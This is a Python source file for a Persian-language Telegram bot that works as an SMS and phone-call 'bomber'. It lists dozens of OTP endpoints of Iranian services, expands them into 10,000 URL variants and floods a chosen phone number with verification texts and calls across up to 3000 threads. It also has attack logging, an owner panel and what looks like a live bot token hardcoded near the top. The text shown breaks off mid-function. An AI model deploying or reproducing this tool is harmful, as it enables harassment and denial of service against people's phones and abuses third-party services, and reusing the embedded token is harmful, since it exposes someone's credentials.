#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
☢️ mobin BOT — Single File Edition v2 (Multi-Owner + Multi-Force-Join + Blacklist)
Owners: @MBNUMB
"""

# ═══════════════════════════════════════════════════════
#  🔧 CONFIG — اینجا رو پر کن
# ═══════════════════════════════════════════════════════
BOT_TOKEN        = "9046620408:AAGAZwCxcdQIWG5CPP8xQ687XvnnB9rJ0Lk"

# 👑 چند مالک
OWNER_IDS = [7450515283]

# 📢 کانال‌های جوین اجباری (بدون @)
FORCE_CHANNELS = ["IMNUMBAM"]

MIN_DURATION     = 5
MAX_DURATION     = 7200
DEFAULT_THREADS  = 800
MAX_THREADS      = 3000
DB_PATH          = "nuker.db"
# ═══════════════════════════════════════════════════════

import os, sys, time, json, random, sqlite3, threading, traceback
import requests
import telebot
from telebot import types
from concurrent.futures import ThreadPoolExecutor, as_completed
from collections import defaultdict
from urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

def is_owner(uid):
    return uid in OWNER_IDS

# ═══════════════════ 🎨 RAW API (برای style دکمه‌ها) ═══════════════════
def _send_raw(method, **payload):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        r = requests.post(url, json=payload, timeout=30)
        return r.json()
    except Exception as e:
        print(f"[RAW ERROR] {e}")
        return {"ok": False}

def btn(text, data, style=None):
    b = {"text": text, "callback_data": data}
    if style: b["style"] = style
    return b

def btn_url(text, url, style=None):
    b = {"text": text, "url": url}
    if style: b["style"] = style
    return b

def kb(*rows): return {"inline_keyboard": list(rows)}

def send_colored(chat_id, text, keyboard=None, parse_mode="HTML", disable_preview=True):
    payload = {"chat_id": chat_id, "text": text, "parse_mode": parse_mode,
               "disable_web_page_preview": disable_preview}
    if keyboard: payload["reply_markup"] = json.dumps(keyboard)
    return _send_raw("sendMessage", **payload)

def edit_colored(chat_id, msg_id, text, keyboard=None, parse_mode="HTML"):
    payload = {"chat_id": chat_id, "message_id": msg_id, "text": text, "parse_mode": parse_mode}
    if keyboard: payload["reply_markup"] = json.dumps(keyboard)
    return _send_raw("editMessageText", **payload)

def answer_cb(cb_id, text="", alert=False):
    return _send_raw("answerCallbackQuery", callback_query_id=cb_id, text=text, show_alert=alert)

# ═══════════════════ 🗄️ DATABASE ═══════════════════
_db_lock = threading.Lock()
def _conn():
    c = sqlite3.connect(DB_PATH, check_same_thread=False)
    c.row_factory = sqlite3.Row
    return c

def init_db():
    with _db_lock:
        c = _conn()
        c.executescript("""
        CREATE TABLE IF NOT EXISTS users(
            id INTEGER PRIMARY KEY, username TEXT, first_name TEXT,
            joined_at INTEGER, is_blocked INTEGER DEFAULT 0,
            total_attacks INTEGER DEFAULT 0, total_sent INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS attacks(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER, target TEXT, mode TEXT,
            duration INTEGER, sent INTEGER, failed INTEGER,
            started INTEGER, ended INTEGER
        );
        CREATE TABLE IF NOT EXISTS blacklist(
            phone TEXT PRIMARY KEY,
            added_by INTEGER,
            added_at INTEGER,
            reason TEXT
        );
        CREATE TABLE IF NOT EXISTS settings(key TEXT PRIMARY KEY, value TEXT);
        """)
        c.commit(); c.close()

def db_add_user(uid, uname, fname):
    with _db_lock:
        c = _conn()
        c.execute("INSERT OR IGNORE INTO users(id,username,first_name,joined_at) VALUES(?,?,?,?)",
                  (uid, uname, fname, int(time.time())))
        c.commit(); c.close()

def db_get_user(uid):
    with _db_lock:
        c = _conn()
        r = c.execute("SELECT * FROM users WHERE id=?", (uid,)).fetchone()
        c.close()
        return dict(r) if r else None

def db_block(uid, state):
    with _db_lock:
        c = _conn()
        c.execute("UPDATE users SET is_blocked=? WHERE id=?", (1 if state else 0, uid))
        c.commit(); c.close()

def db_all_users():
    with _db_lock:
        c = _conn()
        rows = c.execute("SELECT * FROM users ORDER BY joined_at DESC").fetchall()
        c.close()
        return [dict(r) for r in rows]

def db_log_attack(uid, target, mode, dur, sent, failed):
    with _db_lock:
        c = _conn()
        now = int(time.time())
        c.execute("""INSERT INTO attacks(user_id,target,mode,duration,sent,failed,started,ended)
                     VALUES(?,?,?,?,?,?,?,?)""",
                  (uid, target, mode, dur, sent, failed, now-dur, now))
        c.execute("UPDATE users SET total_attacks=total_attacks+1, total_sent=total_sent+? WHERE id=?",
                  (sent, uid))
        c.commit(); c.close()

def db_global_stats():
    with _db_lock:
        c = _conn()
        u = c.execute("SELECT COUNT(*) FROM users").fetchone()[0]
        a = c.execute("SELECT COUNT(*) FROM attacks").fetchone()[0]
        s = c.execute("SELECT COALESCE(SUM(sent),0) FROM attacks").fetchone()[0]
        cl = c.execute("SELECT COUNT(*) FROM attacks WHERE mode='CALL'").fetchone()[0]
        bl = c.execute("SELECT COUNT(*) FROM blacklist").fetchone()[0]
        c.close()
        return {"users": u, "attacks": a, "sent": s, "calls": cl, "blacklist": bl}

def db_user_attacks(uid, limit=10):
    with _db_lock:
        c = _conn()
        rows = c.execute("SELECT * FROM attacks WHERE user_id=? ORDER BY id DESC LIMIT ?",
                         (uid, limit)).fetchall()
        c.close()
        return [dict(r) for r in rows]

# 🚫 Blacklist helpers
def normalize_phone(n: str) -> str:
    n = (n or "").replace(" ", "").replace("-", "").replace("+", "").strip()
    if n.startswith("98") and len(n) == 12: n = "0" + n[2:]
    elif n.startswith("9") and len(n) == 10:  n = "0" + n
    elif not n.startswith("0") and len(n) == 10: n = "0" + n
    return n

def db_is_blacklisted(phone: str) -> bool:
    p = normalize_phone(phone)
    with _db_lock:
        c = _conn()
        r = c.execute("SELECT 1 FROM blacklist WHERE phone=?", (p,)).fetchone()
        c.close()
        return bool(r)

def db_blacklist_add(phone: str, by: int, reason: str = ""):
    p = normalize_phone(phone)
    with _db_lock:
        c = _conn()
        c.execute("INSERT OR REPLACE INTO blacklist(phone,added_by,added_at,reason) VALUES(?,?,?,?)",
                  (p, by, int(time.time()), reason))
        c.commit(); c.close()
    return p

def db_blacklist_remove(phone: str) -> bool:
    p = normalize_phone(phone)
    with _db_lock:
        c = _conn()
        cur = c.execute("DELETE FROM blacklist WHERE phone=?", (p,))
        c.commit()
        n = cur.rowcount
        c.close()
    return n > 0

def db_blacklist_list(limit=50):
    with _db_lock:
        c = _conn()
        rows = c.execute("SELECT * FROM blacklist ORDER BY added_at DESC LIMIT ?", (limit,)).fetchall()
        c.close()
        return [dict(r) for r in rows]

init_db()

# ═══════════════════ 🌐 APIs ═══════════════════
BASE_APIS = [
    {"n":"Gap","u":"https://core.gap.im/v1/user/add.json","m":"GET","p":{"mobile":"{t}"},"t":"params"},
    {"n":"SnappFood","u":"https://snappfood.ir/mobile/v4/user/loginMobileWithNoPass","m":"POST","d":{"cellphone":"{t}"},"t":"data"},
    {"n":"Tapsi","u":"https://tap33.me/api/v2/user","m":"POST","j":{"credential":{"phoneNumber":"{t}","role":"PASSENGER"}},"t":"json"},
    {"n":"Torob","u":"https://api.torob.com/v4/user/phone/send-pin/","m":"GET","p":{"phone_number":"{t}"},"t":"params"},
    {"n":"Sheypoor","u":"https://www.sheypoor.com/api/v10.0.0/auth/send","m":"POST","j":{"username":"{t}"},"t":"json"},
    {"n":"Okala","u":"https://apigateway.okala.com/api/voyager/C/CustomerAccount/OTPRegister","m":"POST","j":{"mobile":"{t}"},"t":"json"},
    {"n":"Alibaba","u":"https://ws.alibaba.ir/api/v3/account/mobile/otp","m":"POST","j":{"phoneNumber":"{t}"},"t":"json"},
    {"n":"SnappMarket","u":"https://api.snapp.market/mart/v1/user/loginMobileWithNoPass","m":"POST","p":{"cellphone":"{t}"},"t":"params"},
    {"n":"SnappTrip","u":"https://platform-api.snapptrip.com/profile/auth/request-otp","m":"POST","j":{"phoneNumber":"{t}"},"t":"json"},
    {"n":"Filmnet","u":"https://filmnet.ir/api-v2/access-token/users/{t}%20/otp","m":"GET","t":"none"},
    {"n":"Anar","u":"https://anar-store.ir/api/v1/sessions/login_request","m":"POST","j":{"mobile_phone":"{t}"},"t":"json"},
    {"n":"Azki","u":"https://www.azki.com/api/core/v2/app/auth/check-login-availability","m":"POST","j":{"phoneNumber":"{t}"},"t":"json"},
    {"n":"DrDr","u":"https://drdr.ir/api/v3/auth/login/mobile/init/","m":"POST","j":{"mobile":"{t}"},"t":"json"},
    {"n":"Lendo","u":"https://api.lendo.ir/api/customer/auth/send-otp","m":"POST","j":{"mobile":"{t}"},"t":"json"},
    {"n":"Kilid","u":"https://kilid.com/api/uaa/portal/auth/v1/otp","m":"POST","d":"{t}","t":"data"},
    {"n":"Basalam","u":"https://services.basalam.com/web/v1/auth/captcha/otp-request","m":"POST","j":{"mobile":"{t}"},"t":"json"},
    {"n":"Divar","u":"https://api.divar.ir/v8/authenticate/signinup/code","m":"POST","j":{"phoneNumber":"{intl}"},"t":"json"},
    {"n":"Snapp","u":"https://digitalsignup.snapp.ir/ds3/api/v3/otp","m":"POST","j":{"cellphone":"{t}"},"t":"json"},
    {"n":"Pindo","u":"https://api.pindo.ir/v1/user/login-register/","m":"POST","j":{"phone":"{t}"},"t":"json"},
    {"n":"MeliGold","u":"https://melligold.com/api/v1/authentication/login-register/","m":"POST","j":{"mobile":"{t}"},"t":"json"},
    {"n":"Talasea","u":"https://api.talasea.app/api/auth/sentOTP","m":"POST","j":{"phoneNumber":"{t}"},"t":"json"},
    {"n":"WallGold","u":"https://api.wallgold.ir/api/v1/auth/otp/send","m":"POST","j":{"mobileNumber":"{t}"},"t":"json"},
    {"n":"Jabama","u":"https://gw.jabama.com/api/v4/account/send-code","m":"POST","j":{"mobile":"{t}"},"t":"json"},
    {"n":"SnappDoctor","u":"https://api.snapp.doctor/userauth/otp","m":"GET","p":{"mobile":"{t}"},"t":"params"},
    {"n":"SnappTaxi","u":"https://app.snapp.taxi/api/api-passenger-oauth/v3/mutotp","m":"POST","j":{"cellphone":"{t}"},"t":"json"},
    {"n":"Bamilo","u":"https://www.bamilo.com/api/rest/v1/mobile/request-login-code","m":"POST","j":{"phone":"{t}"},"t":"json"},
    {"n":"Digikala","u":"https://api.digikala.com/v1/user/authenticate/","m":"POST","j":{"username":"{t}"},"t":"json"},
    {"n":"Zarinpal","u":"https://api.zarinpal.com/otp/v1/request","m":"POST","j":{"mobile":"{t}"},"t":"json"},
    {"n":"Nobat","u":"https://api.nobat.ir/patient/login/phone","m":"POST","j":{"mobile":"{t}"},"t":"json"},
    {"n":"Digify","u":"https://backend.digify.shop/user/merchant/otp/","m":"POST","j":{"phone_number":"{t}"},"t":"json"},
    {"n":"Tlyn","u":"https://my.tlyn.ir/api/v1/auth/send-otp","m":"POST","j":{"phone_number":"{t}"},"t":"json"},
    {"n":"MilliGold","u":"https://milli.gold/api/v1/public/otp","m":"POST","j":{"mobileNumber":"{intl}"},"t":"json"},
    {"n":"Saraf","u":"https://api.saraf.app/v2/account/login","m":"POST","j":{"phone":"{t}"},"t":"json"},
    {"n":"Shab","u":"https://api.shab.ir/api/fa/sandbox/v_1_4/auth/login-otp","m":"POST","j":{"mobile":"{t}"},"t":"json"},
    {"n":"Ghabzino","u":"https://application2.billingsystem.ayantech.ir/WebServices/Core.svc/requestActivationCode","m":"POST","j":{"Parameters":{"MobileNumber":"{t}"}},"t":"json"},
    {"n":"CALL-Torob","u":"https://api.torob.com/v4/user/phone/send-voice-otp/","m":"GET","p":{"phone_number":"{t}"},"t":"params","c":True},
    {"n":"CALL-Alibaba","u":"https://ws.alibaba.ir/api/v3/account/call/otp","m":"POST","j":{"phoneNumber":"{t}"},"t":"json","c":True},
    {"n":"CALL-Divar","u":"https://api.divar.ir/v8/authenticate/signinup/code","m":"POST","j":{"phoneNumber":"{intl}","method":"call"},"t":"json","c":True},
    {"n":"CALL-Snapp","u":"https://digitalsignup.snapp.ir/ds3/api/v3/otp","m":"POST","j":{"cellphone":"{t}","attestation_method":"call"},"t":"json","c":True},
]

_CDNS = ["", "api.", "ws.", "core.", "gw.", "platform-", "app.", "services.", "mobile.", "v2.", "v3."]
_VER  = [1, 2, 3, 4, 5, 6, 7, 8, 9]

def _variant(base):
    v = dict(base)
    u = base["u"]
    cdn = random.choice(_CDNS)
    if cdn and cdn not in u and "://" in u:
        u = u.replace("://", f"://{cdn}", 1)
    for old in ["/v1/", "/v2/", "/v3/", "/v4/", "/v5/", "/v8/", "/v10.0.0/"]:
        if old in u:
            u = u.replace(old, f"/v{random.choice(_VER)}/"); break
    v["u"] = u
    v["n"] = f"{base['n']}#{len(u)%997}"
    return v

def generate_10k():
    pool = list(BASE_APIS); seen = set(); attempts = 0
    while len(pool) < 10000 and attempts < 200000:
        attempts += 1
        v = _variant(random.choice(BASE_APIS))
        if v["u"] in seen: v["n"] = f"{v['n']}_{attempts}"
        seen.add(v["u"]); pool.append(v)
    while len(pool) < 10000:
        b = random.choice(BASE_APIS).copy(); b["n"] = f"{b['n']}@{len(pool)}"; pool.append(b)
    return pool[:10000]

ALL_APIS  = generate_10k()
SMS_APIS  = [a for a in ALL_APIS if not a.get("c")]
CALL_APIS = [a for a in ALL_APIS if a.get("c")]
print(f"[+] Loaded {len(ALL_APIS)} APIs | SMS: {len(SMS_APIS)} | CALL: {len(CALL_APIS)}")

# ═══════════════════ 💥 BOMBER ENGINE ═══════════════════
UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
]

class Bomber:
    def __init__(self, target, mode="SMS"):
        self.target = normalize_phone(target)
        self.intl   = "+98" + self.target[1:] if self.target.startswith("0") else self.target
        self.mode   = mode.upper()
        self.sent = 0; self.failed = 0; self.calls = 0
        self.lock = threading.Lock(); self.stop_flag = False
        self.blocked_early = db_is_blacklisted(self.target)

    def _subst(self, o):
        if isinstance(o, dict): return {k: self._subst(v) for k, v in o.items()}
        if isinstance(o, str):  return o.replace("{t}", self.target).replace("{intl}", self.intl)
        return o

    def _fire(self, api, session):
        if self.stop_flag: return
        # 🚫 اگر شماره در blacklist رفت وسط کار، ارسال متوقف شود
        if self.mode in ("SMS", "NUCLEAR") and db_is_blacklisted(self.target):
            self.stop_flag = True
            return
        try:
            h = {"User-Agent": random.choice(UAS),
                 "Accept": "application/json, text/plain, */*",
                 "Accept-Language": "en-US,en;q=0.9,fa;q=0.8"}
            url = api["u"].replace("{t}", self.target).replace("{intl}", self.intl)
            t = api.get("t", "none"); m = api.get("m", "GET")
            if m == "GET":
                r = session.get(url, params=self._subst(api.get("p", {})), headers=h, timeout=3, verify=False)
            else:
                if t == "json":
                    r = session.post(url, json=self._subst(api.get("j", {})), headers=h, timeout=3, verify=False)
                elif t == "data":
                    d = api.get("d", {})
                    d = self._subst(d) if isinstance(d, dict) else str(d).replace("{t}", self.target)
                    r = session.post(url, data=d, headers=h, timeout=3, verify=False)
                else:
                    r = session.post(url, headers=h, timeout=3, verify=False)
            ok = r.status_code in (200, 201, 202, 204)
            with self.lock:
                if ok:
                    self.sent += 1
                    if api.get("c"): self.calls += 1
                else:
                    self.failed += 1
        except Exception:
            with self.lock: self.failed += 1

    def _worker(self, apis):
        session = requests.Session()
        while not self.stop_flag:
            for api in apis:
                if self.stop_flag: break
                self._fire(api, session)

    def run(self, duration, threads, on_tick=None):
        if self.blocked_early:
            return 0, 0, 0
        self.stop_flag = False
        apis = CALL_APIS if self.mode == "CALL" else (ALL_APIS if self.mode == "NUCLEAR" else SMS_APIS)
        chunks = [[] for _ in range(threads)]
        for i, a in enumerate(apis): chunks[i % threads].append(a)
        chunks = [c for c in chunks if c]

        start = time.time()
        with ThreadPoolExecutor(max_workers=threads) as ex:
            futures = [ex.submit(self._worker, ch) for ch in chunks]
            end = start + duration
            while time.time() < end and not self.stop_flag:
                time.sleep(1.2)
                if on_tick:
                    try: on_tick(self.sent, self.failed, self.calls, time.time()-start)
                    except: pass
            self.stop_flag = True
            for f in as_completed(futures, timeout=3): pass
        return self.sent, self.failed, self.calls

    def stop(self): self.stop_flag = True

# ═══════════════════ 🤖 BOT SETUP ═══════════════════
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")
user_state  = {}
ACTIVE_ATTACKS = {}

# ─── چک جوین روی هر دو کانال ───
def _joined_one(uid, channel):
    try:
        r = requests.get(
            f"https://api.telegram.org/bot{BOT_TOKEN}/getChatMember",
            params={"chat_id": f"@{channel}", "user_id": uid},
            timeout=10
        ).json()
        if not r.get("ok"): return False
        return r["result"]["status"] in ("member", "administrator", "creator")
    except Exception:
        return False

def missing_channels(uid):
    return [ch for ch in FORCE_CHANNELS if not _joined_one(uid, ch)]

def force_join_text(missing=None):
    missing = missing or FORCE_CHANNELS
    links = "\n".join(
        f"📢 <a href=\"https://t.me/{ch}\">@{ch}</a>" for ch in missing
    )
    return f"""
🔒 <b>عضویت اجباری هستش عشقم</b>

برای استفاده از ربات باید در <b>همه</b> کانال‌های زیر عضو شی:

{links}

بعده عضویت روی <b>✅ عضو شدم</b> بزن.
"""

def force_join_kb(missing=None):
    missing = missing or FORCE_CHANNELS
    rows = [[btn_url(f"📢 عضویت تو @{ch}", f"https://t.me/{ch}", "primary")] for ch in missing]
    rows.append([btn("✅ عضو شدم", "check_join", "success")])
    return {"inline_keyboard": rows}

# ═══════════════════ 🎛️ MENUS ═══════════════════

def main_menu_kb(uid):
    rows = [
        [btn("💥 شروع مورد عنایت قرار دادن سوژه", "attack_menu", "danger"),
         btn("📊 آمار زنده", "live_stats", "primary")],
        [btn("📈 آمار من", "my_stats", "success"),
         btn("📡 آمار کل", "global_stats", "primary")],
        [btn("🚫 غیرفعال‌سازی SMS بمبر", "disable_sms", "danger")],
        [btn("ℹ️ راهنما غیرفعاله", "help", "primary"),
         btn("💬 مثلا پشتیبانی مبین", "support", "primary")],
    ]
    if is_owner(uid):
        rows.append([btn("👑 پنل مالک", "owner_panel", "danger")])
    return {"inline_keyboard": rows}

def attack_menu_kb():
    return {"inline_keyboard": [
        [btn("📩 حمله پیامکی", "mode_SMS", "primary")],
        [btn("📞 حمله تماسی", "mode_CALL", "primary")],
        [btn("☢️ حالت هسته‌ای (هر دو)", "mode_NUCLEAR", "danger")],
        [btn("◀️ بازگشت", "back_main", "danger")],
    ]}

def owner_menu_kb():
    return {"inline_keyboard": [
        [btn("📢 پیام همگانی", "o_broadcast", "primary"),
         btn("✉️ پیام به کاربر", "o_msg_user", "primary")],
        [btn("🚫 بلاک کاربر", "o_block", "danger"),
         btn("✅ آنبلاک کاربر", "o_unblock", "success")],
        [btn("📊 آمار کل", "o_stats", "primary"),
         btn("📡 مانیتور زنده", "o_monitor", "danger")],
        [btn("👥 لیست کاربران", "o_users_0", "primary"),
         btn("🔍 جستجوی کاربر", "o_find", "primary")],
        [btn("🚫 مدیریت Blacklist", "o_blacklist", "danger")],
        [btn("⚙️ تنظیمات ربات", "o_settings", "primary")],
        [btn("📥 بکاپ دیتابیس", "o_backup", "success")],
        [btn("◀️ بازگشت", "back_main", "danger")],
    ]}

def confirm_kb(target, mode, dur):
    return {"inline_keyboard": [
        [btn(f"🔥 شروع حمله ({dur}s)", f"go_{target}_{mode}_{dur}", "danger")],
        [btn("❌ لغو", "back_main", "danger")],
    ]}

# ═══════════════════ 📨 HANDLERS ═══════════════════
@bot.message_handler(commands=["start"])
def cmd_start(m):
    uid = m.from_user.id
    db_add_user(uid, m.from_user.username or "", m.from_user.first_name or "")

    if not is_owner(uid):
        miss = missing_channels(uid)
        if miss:
            send_colored(m.chat.id, force_join_text(miss), force_join_kb(miss))
            return

    txt = f"""
⚡️ <b>به ربات MOBIN خوش اومدی😔😂</b> ⚡️

👤 تو: {m.from_user.first_name}
🆔 آیدیت: <code>{uid}</code>

☢️ <b>قدرت‌ها:</b>
├ <b>10,000+</b> API فعال
├ حمله پیامکی (SMS)
├ حمله تماسی (CALL)
├ حالت هسته‌ای برای ترکوندن سوژه
└ Blacklist برای غیرفعال‌سازی

🎯 برای شروع روی <b>💥 شروع انفجار</b> بزن قلبه داداش.
"""
    send_colored(m.chat.id, txt, main_menu_kb(uid))

@bot.message_handler(commands=["panel"])
def cmd_panel(m):
    if not is_owner(m.from_user.id): return
    send_colored(m.chat.id, "👑 <b>پنل مالک</b>", owner_menu_kb())

# ═══════════ CALLBACK ROUTER ═══════════
@bot.callback_query_handler(func=lambda c: True)
def on_cb(c):
    uid = c.from_user.id
    data = c.data
    chat = c.message.chat.id
    mid  = c.message.message_id

    if not is_owner(uid):
        miss = missing_channels(uid)
        if miss:
            answer_cb(c.id, "❌ اول در همه کانال‌ها عضو شو!", alert=True)
            edit_colored(chat, mid, force_join_text(miss), force_join_kb(miss))
            return

    u = db_get_user(uid)
    if u and u["is_blocked"] and not is_owner(uid):
        answer_cb(c.id, " 🚫 شما بلاک هستید .", alert=True)
        return

    answer_cb(c.id)

    # ─── منوها ───
    if data == "back_main":
        edit_colored(chat, mid, "🏠 <b>منوی اصلی</b>", main_menu_kb(uid))

    elif data == "check_join":
        miss = missing_channels(uid)
        if miss:
            answer_cb(c.id, f"❌ هنوز در {len(miss)} کانال عضو نشدی!", alert=True)
        else:
            edit_colored(chat, mid, "✅ عضویت تایید شد!\n\nاز /start استفاده کن.")

    elif data == "attack_menu":
        edit_colored(chat, mid, "🎯 <b>حالت حمله رو انتخاب کن:</b>", attack_menu_kb())

    elif data.startswith("mode_"):
        mode = data.split("_", 1)[1]
        user_state[uid] = {"step": "await_target", "mode": mode}
        edit_colored(chat, mid,
            f"🎯 حالت: <b>{mode}</b>\n\n📱 شماره هدف رو بفرست (مثلا <code>09123456789</code>):",
            {"inline_keyboard": [[btn("❌ لغو", "back_main", "danger")]]})

    # 🚫 غیرفعال‌سازی SMS بمبر
    elif data == "disable_sms":
        user_state[uid] = {"step": "await_disable_phone"}
        edit_colored(chat, mid, """
🚫 <b>غیرفعال‌سازی SMS بمبر</b>

شماره‌ای که می‌خواهی روی آن حمله  کار نکند را بفرست:

مثال: <code>09123456789</code>

⚠️ پس از ثبت، این شماره به <b>Blacklist</b> اضافه می‌شود و هیچ حمله SMS روی آن اجرا نخواهد شد.
""", {"inline_keyboard": [[btn("❌ لغو", "back_main", "danger")]]})

    # ─── آمار ───
    elif data == "live_stats":
        s = db_global_stats()
        edit_colored(chat, mid, f"""
📊 <b>آمار زنده</b>

👥 کاربران: <code>{s['users']:,}</code>
💥 حملات: <code>{s['attacks']:,}</code>
📩 پیامک: <code>{s['sent']:,}</code>
📞 تماس: <code>{s['calls']:,}</code>
🚫 Blacklist: <code>{s['blacklist']:,}</code>
🌐 API: <code>{len(ALL_APIS):,}</code>

🕐 {time.strftime('%H:%M:%S')}
""", {"inline_keyboard": [
        [btn("🔄 بروزرسانی", "live_stats", "primary")],
        [btn("◀️ برگرد", "back_main", "danger")]]})

    elif data == "my_stats":
        u = db_get_user(uid) or {}
        attacks = db_user_attacks(uid, 5)
        hist = "\n".join(f"• <code>{a['target']}</code> [{a['mode']}] → {a['sent']:,} ✅" for a in attacks) \
               or "<i>هنوز حمله‌ای نکردی</i>"
        edit_colored(chat, mid, f"""
📈 <b>آمار تو</b>

👤 {u.get('first_name','?')}
💥 حملات: <code>{u.get('total_attacks',0):,}</code>
📩 ارسال کل: <code>{u.get('total_sent',0):,}</code>

🕐 آخرین حملات:
{hist}
""", {"inline_keyboard": [[btn("◀️ بازگشت", "back_main", "danger")]]})

    elif data == "global_stats":
        s = db_global_stats()
        edit_colored(chat, mid, f"""
📡 <b>آمار کل سیستم</b>

👥 کاربران: <code>{s['users']:,}</code>
?? کل حملات: <code>{s['attacks']:,}</code>
📩 پیامک: <code>{s['sent']:,}</code>
📞 تماس: <code>{s['calls']:,}</code>
🚫 Blacklist: <code>{s['blacklist']:,}</code>
🌐 APIها: <code>{len(ALL_APIS):,}</code>
""", {"inline_keyboard": [[btn("◀️ بازگشت", "back_main", "danger")]]})

    elif data == "help":
        edit_colored(chat, mid, f"""
📖 <b>راهنما</b>

1️⃣ 💥 شروع انفجار
2️⃣ حالت: SMS / CALL / هسته‌ای
3️⃣ شماره هدف
4️⃣ مدت زمان (ثانیه)
5️⃣ تایید

🚫 <b>غیرفعال‌سازی SMS بمبر:</b>
از منوی اصلی → «🚫 غیرفعال‌سازی SMS بمبر» → شماره را بفرست.
از آن به بعد هیچ پیامکی به آن شماره ارسال نمی‌شود.

📢 کانال‌ها: {", ".join("@"+c for c in H_Plu3)}
""", {"inline_keyboard": [[btn("◀️ بازگشت", "back_main", "danger")]]})

    elif data == "support":
        owners = " | ".join(f'<a href="tg://user?id={o}">{o}</a>' for o in OWNER_IDS)
        edit_colored(chat, mid, f"""
💬 <b>پشتیبانی</b>

👑 مالکان: {owners}
📢 کانال‌ها: {", ".join("@"+c for c in H_Plu3)}
""", {"inline_keyboard": [[btn("◀️ بازگشت", "back_main", "danger")]]})

    # ─── پنل مالک ───
    elif data == "owner_panel":
        if not is_owner(uid): return
        edit_colored(chat, mid, "👑 <b>پنل مالک</b>", owner_menu_kb())

    elif data == "o_stats":
        if not is_owner(uid): return
        s = db_global_stats()
        edit_colored(chat, mid, f"""
👑 <b>آمار کامل (مالک)</b>

👥 کاربران: <code>{s['users']:,}</code>
💥 حملات: <code>{s['attacks']:,}</code>
📩 پیامک: <code>{s['sent']:,}</code>
📞 تماس: <code>{s['calls']:,}</code>
🚫 Blacklist: <code>{s['blacklist']:,}</code>
🌐 API: <code>{len(ALL_APIS):,}</code>
🕐 {time.strftime('%Y-%m-%d %H:%M:%S')}
""", {"inline_keyboard": [[btn("◀️ بازگشت", "owner_panel", "danger")]]})

    elif data == "o_broadcast":
        if not is_owner(uid): return
        user_state[uid] = {"step": "await_broadcast"}
        edit_colored(chat, mid, "📢 <b>پیام همگانی</b>\n\nمتن پیام:",
                     {"inline_keyboard": [[btn("❌ لغو", "owner_panel", "danger")]]})

    elif data == "o_msg_user":
        if not is_owner(uid): return
        user_state[uid] = {"step": "await_msg_uid"}
        edit_colored(chat, mid, "✉️ آیدی عددی کاربر:",
                     {"inline_keyboard": [[btn("❌ لغو", "owner_panel", "danger")]]})

    elif data == "o_block":
        if not is_owner(uid): return
        user_state[uid] = {"step": "await_block_uid"}
        edit_colored(chat, mid, "🚫 آیدی عددی کاربر برای بلاک:",
                     {"inline_keyboard": [[btn("❌ لغو", "owner_panel", "danger")]]})

    elif data == "o_unblock":
        if not is_owner(uid): return
        user_state[uid] = {"step": "await_unblock_uid"}
        edit_colored(chat, mid, "✅ آیدی عددی کاربر برای آنبلاک:",
                     {"inline_keyboard": [[btn("❌ لغو", "owner_panel", "danger")]]})

    # ─── مدیریت Blacklist ───
    elif data == "o_blacklist":
        if not is_owner(uid): return
        items = db_blacklist_list(30)
        if not items:
            text = "🚫 <b>Blacklist خالی است</b>"
        else:
            text = "🚫 <b>Blacklist</b>\n\n"
            for it in items:
                by = it.get("added_by","?")
                text += f"• <code>{it['phone']}</code> — توسط <code>{by}</code>\n"
        edit_colored(chat, mid, text, {"inline_keyboard": [
            [btn("➕ افزودن", "o_bl_add", "danger"),
             btn("➖ حذف", "o_bl_remove", "success")],
            [btn("◀️ بازگشت", "owner_panel", "danger")]]})

    elif data == "o_bl_add":
        if not is_owner(uid): return
        user_state[uid] = {"step": "await_bl_add"}
        edit_colored(chat, mid, "➕ شماره‌ای که می‌خواهی به Blacklist اضافه شود:",
                     {"inline_keyboard": [[btn("❌ لغو", "o_blacklist", "danger")]]})

    elif data == "o_bl_remove":
        if not is_owner(uid): return
        user_state[uid] = {"step": "await_bl_remove"}
        edit_colored(chat, mid, "➖ شماره‌ای که می‌خواهی از Blacklist حذف شود:",
                     {"inline_keyboard": [[btn("❌ لغو", "o_blacklist", "danger")]]})

    # ─── شروع حمله ───
    elif data.startswith("go_"):
        try:
            _, target, mode, dur = data.split("_", 3)
            dur = int(dur)
        except Exception:
            return
        if mode in ("SMS", "NUCLEAR") and db_is_blacklisted(target):
            answer_cb(c.id, "🚫 این شماره در Blacklist است و SMS بمبر روی آن اجرا نمی‌شود.", alert=True)
            return
        _launch_attack(chat, mid, uid, target, mode, dur)

    elif data.startswith("o_users_"):
        if not is_owner(uid): return
        page = int(data.split("_")[-1])
        users = db_all_users(); per = 10
        chunk = users[page*per:(page+1)*per]
        text = f"👥 <b>کاربران</b> — صفحه {page+1}\n\n"
        for u_ in chunk:
            b = "🚫" if u_["is_blocked"] else "✅"
            text += f"{b} <code>{u_['id']}</code> — {u_['first_name'] or '?'} (@{u_['username'] or '-'})\n"
        nav = []
        if page > 0: nav.append(btn("◀️ قبلی", f"o_users_{page-1}", "primary"))
        if (page+1)*per < len(users): nav.append(btn("بعدی ▶️", f"o_users_{page+1}", "primary"))
        rows = [nav] if nav else []
        rows.append([btn("🔙 پنل", "owner_panel", "danger")])
        edit_colored(chat, mid, text, {"inline_keyboard": rows})

    elif data == "o_monitor":
        if not is_owner(uid): return
        s = db_global_stats()
        edit_colored(chat, mid, f"""
📡 <b>مانیتور زنده</b>

⏱ <code>{time.strftime('%H:%M:%S')}</code>
👥 کاربران: <code>{s['users']:,}</code>
💥 حملات: <code>{s['attacks']:,}</code>
📩 ارسال: <code>{s['sent']:,}</code>
🚫 Blacklist: <code>{s['blacklist']:,}</code>
""", {"inline_keyboard": [
